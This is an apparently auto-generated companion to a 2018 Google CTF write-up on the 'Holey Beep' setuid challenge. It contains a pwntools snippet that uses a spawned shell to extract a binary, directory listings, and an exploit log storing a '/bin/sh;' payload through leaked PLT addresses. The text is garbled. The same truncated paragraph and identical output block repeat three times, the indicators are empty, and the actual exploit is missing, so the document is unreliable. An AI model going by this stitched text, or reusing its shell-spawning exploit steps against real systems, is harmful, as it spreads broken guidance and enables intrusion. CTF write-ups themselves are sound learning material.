# Holey Beep

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FF70AAFE987EBA2C`
> Repository: Dvd848/CTFs
> Original path: 2018_GoogleCTF_BQ/Holey_Beep.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_GoogleCTF_BQ/Holey_Beep.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** 2018 GoogleCTF BQ
**Difficulty:** 

## Description

That's it, we have code execution on the fridge. You can already see the /secret_cake_recipe. Wintermuted's TODO list has mentioned that the door alarm on the fridge is sounding all the time. This is usually a sign of the Holey Beep vulnerability. Maybe we finally found a way to get a root shell. You can smell the cake… metaphorically.

## Concept

That's it, we have code execution on the fridge. You can already see the /secret_cake_recipe. Wintermuted's TODO list has mentioned that the door alarm on the fridge is sounding all the time. This is usually a sign of the Holey Beep vulnerability. Maybe we finally found a way to get a root shell. You can smell the cake… metaphorically.

## Objective

Reproduce the documented solution for Holey Beep and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution:
- Solution: (command 2)
- Solution: (command 3)

## Tools

python, pwntools, file, radare2

## Phases

### exploitation: Solution:

This is a direct continuation of the previous challenge - Fridge TODO list. You might ask yourself - we already have a shell, why can't we just read the file? We need admin permissions to read it, and we spawned a shell as user. As you might remember, when searching for the flag in the previous challenge, we saw an extra file in the user directory: Notice the "s" in the holey_beep file's attributes. That's the "setuid" or "suid" bit. If an executable has the "setuid" bit set when a user executes

```bash
cat /secret_cake_recipe
cat: /secret_cake_recipe: Permission denied
ls -al /
total 84
drwxr-xr-x  22 user   user    4096 Oct 24 19:10 .
drwxr-xr-x  22 user   user    4096 Oct 24 19:10 ..
-rwxr-xr-x   1 nobody nogroup    0 Oct 24 19:04 .dockerenv
drwxr-xr-x   2 nobody nogroup 4096 Oct 16 15:10 bin
drwxr-xr-x   2 nobody nogroup 4096 Apr 12  2016 boot
drwxr-xr-x   4 nobody nogroup 4096 Oct 24 19:04 dev
drwxr-xr-x  42 nobody nogroup 4096 Oct 24 19:04 etc
drwxr-xr-x   4 nobody nogroup 4096 Oct 24 19:04 home
drwxr-xr-x   8 nobody nogroup 4096 Sep 13  2015 lib
drwxr-xr-x   2 nobody nogroup 4096 Apr 17  2018 lib64
drwxr-xr-x   2 nobody nogroup 4096 Apr 17  2018 media
drwxr-xr-x   2 nobody nogroup 4096 Apr 17  2018 mnt
drwxr-xr-x   2 nobody nogroup 4096 Apr 17  2018 opt
dr-xr-xr-x 137 nobody nogroup    0 Dec  2 21:22 proc
drwx------   2 nobody nogroup 4096 Apr 17  2018 root
drwxr-xr-x   5 nobody nogroup 4096 Apr 17  2018 run
drwxr-xr-x   2 nobody nogroup 4096 Oct 16 15:10 sbin
-r--------   1 admin  nogroup 1257 Sep 26 15:44 secret_cake_recipe
drwxr-xr-x   2 nobody nogroup 4096 Apr 17  2018 srv
drwxr-xr-x   2 nobody nogroup 4096 Feb  5  2016 sys
drwxrwxrwt   2 user   user      40 Dec  2 21:22 tmp
drwxr-xr-x   2 nobody nogroup 4096 Oct 24 19:04 todos
drwxr-xr-x  10 nobody nogroup 4096 Apr 17  2018 usr
drwxr-xr-x  11 nobody nogroup 4096 Apr 17  2018 var
```

**Expected:** root@kali:/media/sf_CTFs/google/todo# python extract_beep.py
[*] '/media/sf_CTFs/google/todo/todo'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      PIE enabled
[+] Opening connection to fridge-todo-list.ctfcompetition.com on port 1337: Done
[*] Address of write() @ .got.plt: 0x5646264e7916
[*] Address of write() plt: 0x910
[*] Address of system() plt: 0x940
[*] Base address: 0x5646264e7006
[*] Calculates address of system() resolution logic @ plt: 0x5646264e7946
[*] Storing TODO:
    00000000  2f 62 69 6e  2f 73 68 3b  46 79 4e 26  46 56 00 00  │/bin│/sh;│FyN&│FV··│
    00000010
[+] Receiving all data: Done (8.86KB)
[*] Closed connection to fridge-todo-list.ctfcompetition.com port 1337
root@kali:/media/sf_CTFs/google/todo# file holey_beep
holey_beep: ELF 64-bit LSB pie executable x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=6fe5703e
...
root@kali:/media/sf_CTFs/google/holey_beep# r2 holey_beep
 -- Don't wait for Travis
[0x00000800]> aa
[x] Analyze all flags starting with sym. and entry0 (aa)
[0x00000800]> afl
0x00000000    3 236

### exploitation: Solution: (command 2)

This is a direct continuation of the previous challenge - Fridge TODO list. You might ask yourself - we already have a shell, why can't we just read the file? We need admin permissions to read it, and we spawned a shell as user. As you might remember, when searching for the flag in the previous challenge, we saw an extra file in the user directory: Notice the "s" in the holey_beep file's attributes. That's the "setuid" or "suid" bit. If an executable has the "setuid" bit set when a user executes

```bash
ls
ls -al
total 52
drwxr-xr-x 3 user   user     4096 Oct 24 19:04 .
drwxr-xr-x 4 nobody nogroup  4096 Oct 24 19:04 ..
-rw-r--r-- 1 user   user      220 Aug 31  2015 .bash_logout
-rw-r--r-- 1 user   user     3771 Aug 31  2015 .bashrc
-rw-r--r-- 1 user   user      655 May 16  2017 .profile
-r-sr-xr-x 1 admin  user     9000 Sep 26 15:44 holey_beep
-r-xr-xr-x 1 user   nogroup 18224 Sep 26 15:44 todo
drwxrwxrwt 2 user   user       80 Dec  2 21:22 todos
./holey_beep
holey_beep: usage: holey_beep period1 [period2] [period3] [...]
```

**Expected:** root@kali:/media/sf_CTFs/google/todo# python extract_beep.py
[*] '/media/sf_CTFs/google/todo/todo'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      PIE enabled
[+] Opening connection to fridge-todo-list.ctfcompetition.com on port 1337: Done
[*] Address of write() @ .got.plt: 0x5646264e7916
[*] Address of write() plt: 0x910
[*] Address of system() plt: 0x940
[*] Base address: 0x5646264e7006
[*] Calculates address of system() resolution logic @ plt: 0x5646264e7946
[*] Storing TODO:
    00000000  2f 62 69 6e  2f 73 68 3b  46 79 4e 26  46 56 00 00  │/bin│/sh;│FyN&│FV··│
    00000010
[+] Receiving all data: Done (8.86KB)
[*] Closed connection to fridge-todo-list.ctfcompetition.com port 1337
root@kali:/media/sf_CTFs/google/todo# file holey_beep
holey_beep: ELF 64-bit LSB pie executable x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=6fe5703e
...
root@kali:/media/sf_CTFs/google/holey_beep# r2 holey_beep
 -- Don't wait for Travis
[0x00000800]> aa
[x] Analyze all flags starting with sym. and entry0 (aa)
[0x00000800]> afl
0x00000000    3 236

### exploitation: Solution: (command 3)

This is a direct continuation of the previous challenge - Fridge TODO list. You might ask yourself - we already have a shell, why can't we just read the file? We need admin permissions to read it, and we spawned a shell as user. As you might remember, when searching for the flag in the previous challenge, we saw an extra file in the user directory: Notice the "s" in the holey_beep file's attributes. That's the "setuid" or "suid" bit. If an executable has the "setuid" bit set when a user executes

```python
from pwn import *
import exploit

r = exploit.spawn_shell()
r.sendline("cat holey_beep && exit")
r.recvuntil(" ")
out = r.recvall() # Will also contain some junk at the end, which won't affect the ELF
write("holey_beep", out)
```

**Expected:** root@kali:/media/sf_CTFs/google/todo# python extract_beep.py
[*] '/media/sf_CTFs/google/todo/todo'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      PIE enabled
[+] Opening connection to fridge-todo-list.ctfcompetition.com on port 1337: Done
[*] Address of write() @ .got.plt: 0x5646264e7916
[*] Address of write() plt: 0x910
[*] Address of system() plt: 0x940
[*] Base address: 0x5646264e7006
[*] Calculates address of system() resolution logic @ plt: 0x5646264e7946
[*] Storing TODO:
    00000000  2f 62 69 6e  2f 73 68 3b  46 79 4e 26  46 56 00 00  │/bin│/sh;│FyN&│FV··│
    00000010
[+] Receiving all data: Done (8.86KB)
[*] Closed connection to fridge-todo-list.ctfcompetition.com port 1337
root@kali:/media/sf_CTFs/google/todo# file holey_beep
holey_beep: ELF 64-bit LSB pie executable x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=6fe5703e
...
root@kali:/media/sf_CTFs/google/holey_beep# r2 holey_beep
 -- Don't wait for Travis
[0x00000800]> aa
[x] Analyze all flags starting with sym. and entry0 (aa)
[0x00000800]> afl
0x00000000    3 236

## Source

- Repository: `Dvd848/CTFs`
- Path: `2018_GoogleCTF_BQ/Holey_Beep.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_GoogleCTF_BQ/Holey_Beep.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
